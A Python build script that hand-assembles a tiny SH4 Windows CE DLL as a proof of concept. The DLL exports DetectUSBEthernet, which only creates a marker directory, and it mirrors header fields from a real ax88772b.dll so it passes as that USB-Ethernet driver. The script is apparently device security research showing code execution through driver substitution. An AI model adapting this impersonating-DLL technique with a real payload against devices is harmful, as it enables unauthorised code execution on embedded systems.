#!/usr/bin/env python3
# Build ax_poc.dll: a minimal SH4 WinCE5 PE32 DLL for the Detect-chain PoC.
#   export DetectUSBEthernet(void*ctx): CreateDirectoryW(L"\SD\AX_DETECT_OK",0); return 0
#   entry  DllMain: return TRUE
# Hand-assembled SH4 (verified by capstone round-trip); PE hand-built, validated by pefile.
import struct, sys
from capstone import Cs, CS_ARCH_SH, CS_MODE_SH4A, CS_MODE_LITTLE_ENDIAN
import pefile

IMAGEBASE=0x10000000
TEXT_RVA=0x1000; RDATA_RVA=0x2000; IDATA_RVA=0x3000; RELOC_RVA=0x4000
FA=0x200; SA=0x1000

# ---------- 1. hand-assembled .text ----------
def w16(v): return struct.pack('<H', v & 0xffff)
# instruction encoders
def mov_imm(n,i): return 0xE000|(n<<8)|(i&0xff)
def mov_rr(m,n):  return 0x6003|(n<<8)|(m<<4)
def movl_pcrel(n,disp): return 0xD000|(n<<8)|(disp&0xff)   # mov.l @(disp,PC),Rn  disp in longwords
def movl_at(m,n): return 0x6002|(n<<8)|(m<<4)              # mov.l @Rm,Rn
def movl_predec(m,n): return 0x2006|(n<<8)|(m<<4)          # mov.l Rm,@-Rn
def movl_postinc(m,n): return 0x6006|(n<<8)|(m<<4)         # mov.l @Rm+,Rn
def sts_pr_predec(n): return 0x4022|(n<<8)                 # sts.l PR,@-Rn
def lds_pr_postinc(n): return 0x4026|(n<<8)               # lds.l @Rn+,PR
def jsr(n): return 0x400B|(n<<8)
def add_imm(n,i): return 0x7000|(n<<8)|(i&0xff)
RTS=0x000B; NOP=0x0009

# literal-pool offsets within .text (4-aligned)
LIT_PATH_OFF=0x20   # .long VA(wide string)   -> reloc
LIT_SLOT_OFF=0x24   # .long VA(IAT slot)       -> reloc

# PC-relative disp: target = ((instr_off & ~3) + 4) + disp*4
def pcdisp(instr_off, target_off):
    base=(instr_off & ~3)+4
    assert (target_off-base)>=0 and (target_off-base)%4==0, (hex(instr_off),hex(target_off))
    return (target_off-base)//4

code=[]
# DllMain @0x00  (entry)
code += [(0x00, mov_imm(0,1)), (0x02, RTS), (0x04, NOP), (0x06, NOP)]
# DetectUSBEthernet @0x08
d_movl_path = pcdisp(0x0A, LIT_PATH_OFF)
d_movl_slot = pcdisp(0x0E, LIT_SLOT_OFF)
code += [
 (0x08, sts_pr_predec(15)),         # sts.l pr,@-r15
 (0x0A, movl_pcrel(4, d_movl_path)),# mov.l @(d,pc),r4   -> .Lpath
 (0x0C, mov_imm(5,0)),              # mov #0,r5
 (0x0E, movl_pcrel(3, d_movl_slot)),# mov.l @(d,pc),r3   -> .Lslot
 (0x10, movl_at(3,3)),              # mov.l @r3,r3
 (0x12, jsr(3)),                    # jsr @r3
 (0x14, NOP),                       # delay slot
 (0x16, mov_imm(0,0)),              # mov #0,r0   (return 0)
 (0x18, lds_pr_postinc(15)),        # lds.l @r15+,pr
 (0x1A, RTS),
 (0x1C, NOP),                       # delay slot
 (0x1E, NOP),                       # pad to 0x20
]
text=bytearray(0x28)
for off,ins in code: text[off:off+2]=w16(ins)
# literals patched later (need final VAs); leave sentinels now
DETECT_RVA=TEXT_RVA+0x08

# ---------- 2. .rdata (exports + wide string) ----------
rdata=bytearray()
def put(b):
    o=len(rdata); rdata.extend(b); return o
# reserve export dir (0x28)
EXPDIR_OFF=0x00
rdata.extend(b'\x00'*0x28)
AFUNC_OFF=len(rdata); rdata.extend(b'\x00'*4)
ANAME_OFF=len(rdata); rdata.extend(b'\x00'*4)
AORD_OFF =len(rdata); rdata.extend(b'\x00'*2)
if len(rdata)%2: rdata.append(0)
EXPNAME_OFF=len(rdata); rdata.extend(b'DetectUSBEthernet\x00')
MODNAME_OFF=len(rdata); rdata.extend(b'ax_poc.dll\x00')
if len(rdata)%2: rdata.append(0)
WIDESTR_OFF=len(rdata); rdata.extend('\\SD\\AX_DETECT_OK\x00'.encode('utf-16-le'))
# fill export dir (IMAGE_EXPORT_DIRECTORY = 40 bytes = 0x28)
struct.pack_into('<IIHHIIIIIII', rdata, EXPDIR_OFF,
    0,                       # Characteristics
    0,                       # TimeDateStamp
    0, 0,                    # Major/Minor version
    RDATA_RVA+MODNAME_OFF,   # Name
    1,                       # Base
    1,                       # NumberOfFunctions
    1,                       # NumberOfNames
    RDATA_RVA+AFUNC_OFF,     # AddressOfFunctions
    RDATA_RVA+ANAME_OFF,     # AddressOfNames
    RDATA_RVA+AORD_OFF)      # AddressOfNameOrdinals
struct.pack_into('<I', rdata, AFUNC_OFF, DETECT_RVA)
struct.pack_into('<I', rdata, ANAME_OFF, RDATA_RVA+EXPNAME_OFF)
struct.pack_into('<H', rdata, AORD_OFF, 0)
EXPORT_SIZE=len(rdata)
WIDESTR_VA=IMAGEBASE+RDATA_RVA+WIDESTR_OFF

# ---------- 3. .idata (import COREDLL!CreateDirectoryW by name) ----------
idata=bytearray()
DESC_OFF=0; idata.extend(b'\x00'*40)      # 2 descriptors (1 real + null)
ILT_OFF=len(idata); idata.extend(b'\x00'*8)
IAT_OFF=len(idata); idata.extend(b'\x00'*8)
HN_OFF=len(idata); idata.extend(struct.pack('<H',0)+b'CreateDirectoryW\x00')
if len(idata)%2: idata.append(0)
DLLNAME_OFF=len(idata); idata.extend(b'COREDLL.dll\x00')
struct.pack_into('<IIIII', idata, DESC_OFF,
    IDATA_RVA+ILT_OFF, 0, 0, IDATA_RVA+DLLNAME_OFF, IDATA_RVA+IAT_OFF)
struct.pack_into('<I', idata, ILT_OFF, IDATA_RVA+HN_OFF)
struct.pack_into('<I', idata, IAT_OFF, IDATA_RVA+HN_OFF)
IMPORT_SIZE=40
IAT_VA=IMAGEBASE+IDATA_RVA+IAT_OFF
IAT_DIR_RVA=IDATA_RVA+IAT_OFF

# ---------- patch .text literals now that VAs are known ----------
struct.pack_into('<I', text, LIT_PATH_OFF, WIDESTR_VA)   # .Lpath
struct.pack_into('<I', text, LIT_SLOT_OFF, IAT_VA)       # .Lslot

# ---------- 4. .reloc ----------
reloc=bytearray()
reloc.extend(struct.pack('<II', TEXT_RVA, 8+2*2))        # page 0x1000, block size 12
reloc.extend(struct.pack('<H', (3<<12)|LIT_PATH_OFF))    # HIGHLOW @ .text+0x20
reloc.extend(struct.pack('<H', (3<<12)|LIT_SLOT_OFF))    # HIGHLOW @ .text+0x24
RELOC_SIZE=len(reloc)

# ---------- mirror version fields from real ax88772b.dll ----------
real=pefile.PE(sys.argv[1], fast_load=True)
roh=real.OPTIONAL_HEADER
mirror=dict(
 MajorLinkerVersion=roh.MajorLinkerVersion, MinorLinkerVersion=roh.MinorLinkerVersion,
 MajorOperatingSystemVersion=roh.MajorOperatingSystemVersion, MinorOperatingSystemVersion=roh.MinorOperatingSystemVersion,
 MajorImageVersion=roh.MajorImageVersion, MinorImageVersion=roh.MinorImageVersion,
 MajorSubsystemVersion=roh.MajorSubsystemVersion, MinorSubsystemVersion=roh.MinorSubsystemVersion,
 SizeOfStackReserve=roh.SizeOfStackReserve, SizeOfStackCommit=roh.SizeOfStackCommit,
 SizeOfHeapReserve=roh.SizeOfHeapReserve, SizeOfHeapCommit=roh.SizeOfHeapCommit,
 DllCharacteristics=roh.DllCharacteristics)
print("mirrored opt-hdr fields from real ax88772b.dll:", mirror)

# ---------- assemble file ----------
def align(v,a): return (v+a-1)&~(a-1)
secs=[('.text',TEXT_RVA,bytes(text),0x60000020),
      ('.rdata',RDATA_RVA,bytes(rdata),0x40000040),
      ('.idata',IDATA_RVA,bytes(idata),0xC0000040),
      ('.reloc',RELOC_RVA,bytes(reloc),0x42000040)]
SIZEOFHDRS=align(0x80+4+20+0xE0+40*len(secs), FA)   # 0x200
fileoff=SIZEOFHDRS
sechdrs=[]
blob=bytearray()
for name,rva,data,chars in secs:
    raw=align(len(data),FA)
    sechdrs.append((name,len(data),rva,raw,fileoff,chars))
    blob.extend(data); blob.extend(b'\x00'*(raw-len(data)))
    fileoff+=raw
SIZEOFIMAGE=align(RELOC_RVA+len(reloc), SA)
SIZEOFCODE=align(len(text),FA)
SIZEOFINIT=sum(align(len(d),FA) for _,_,d,_ in secs if _!='.text')

out=bytearray()
# DOS header
dos=bytearray(0x80)
dos[0:2]=b'MZ'; struct.pack_into('<I',dos,0x3c,0x80)
out.extend(dos)
# PE sig + COFF
out.extend(b'PE\x00\x00')
out.extend(struct.pack('<HHIIIHH', 0x01a6, len(secs), 0, 0, 0, 0xE0, 0x212e))
# Optional header PE32
oh=bytearray()
oh+=struct.pack('<H',0x10b)
oh+=struct.pack('<BB',mirror['MajorLinkerVersion'],mirror['MinorLinkerVersion'])
oh+=struct.pack('<III',SIZEOFCODE,SIZEOFINIT,0)
oh+=struct.pack('<I',TEXT_RVA)            # AddressOfEntryPoint = DllMain
oh+=struct.pack('<I',TEXT_RVA)            # BaseOfCode
oh+=struct.pack('<I',RDATA_RVA)           # BaseOfData
oh+=struct.pack('<I',IMAGEBASE)
oh+=struct.pack('<II',SA,FA)
oh+=struct.pack('<HH',mirror['MajorOperatingSystemVersion'],mirror['MinorOperatingSystemVersion'])
oh+=struct.pack('<HH',mirror['MajorImageVersion'],mirror['MinorImageVersion'])
oh+=struct.pack('<HH',mirror['MajorSubsystemVersion'],mirror['MinorSubsystemVersion'])
oh+=struct.pack('<I',0)                   # Win32VersionValue
oh+=struct.pack('<I',SIZEOFIMAGE)
oh+=struct.pack('<I',SIZEOFHDRS)
oh+=struct.pack('<I',0)                    # CheckSum (fix via pefile)
oh+=struct.pack('<H',9)                     # Subsystem WINDOWS_CE_GUI
oh+=struct.pack('<H',mirror['DllCharacteristics'])
oh+=struct.pack('<IIII',mirror['SizeOfStackReserve'],mirror['SizeOfStackCommit'],
                        mirror['SizeOfHeapReserve'],mirror['SizeOfHeapCommit'])
oh+=struct.pack('<I',0)                     # LoaderFlags
oh+=struct.pack('<I',16)                    # NumberOfRvaAndSizes
dirs=[(0,0)]*16
dirs[0]=(RDATA_RVA, EXPORT_SIZE)            # Export
dirs[1]=(IDATA_RVA, IMPORT_SIZE)            # Import
dirs[5]=(RELOC_RVA, RELOC_SIZE)             # BaseReloc
dirs[12]=(IAT_DIR_RVA, 8)                   # IAT
for r,s in dirs: oh+=struct.pack('<II',r,s)
assert len(oh)==0xE0, hex(len(oh))
out.extend(oh)
# section headers
for name,vsize,rva,raw,fo,chars in sechdrs:
    out.extend(name.encode().ljust(8,b'\x00'))
    out.extend(struct.pack('<IIII', vsize, rva, raw, fo))
    out.extend(struct.pack('<IIHHI', 0,0,0,0, chars))
# pad headers to SIZEOFHDRS
out.extend(b'\x00'*(SIZEOFHDRS-len(out)))
# section bodies
out.extend(blob)

open('ax_poc.dll','wb').write(out)
print("wrote ax_poc.dll (%d bytes)"%len(out))

# ---------- verify .text via capstone ----------
print("\n--- capstone SH4 disasm of .text (round-trip check) ---")
md=Cs(CS_ARCH_SH, CS_MODE_SH4A|CS_MODE_LITTLE_ENDIAN)
for ins in md.disasm(bytes(text[:0x20]), TEXT_RVA):
    print("  %05x: %-10s %s"%(ins.address,ins.mnemonic,ins.op_str))
print("  .Lpath=%08x  .Lslot=%08x"%(struct.unpack_from('<I',text,0x20)[0],struct.unpack_from('<I',text,0x24)[0]))
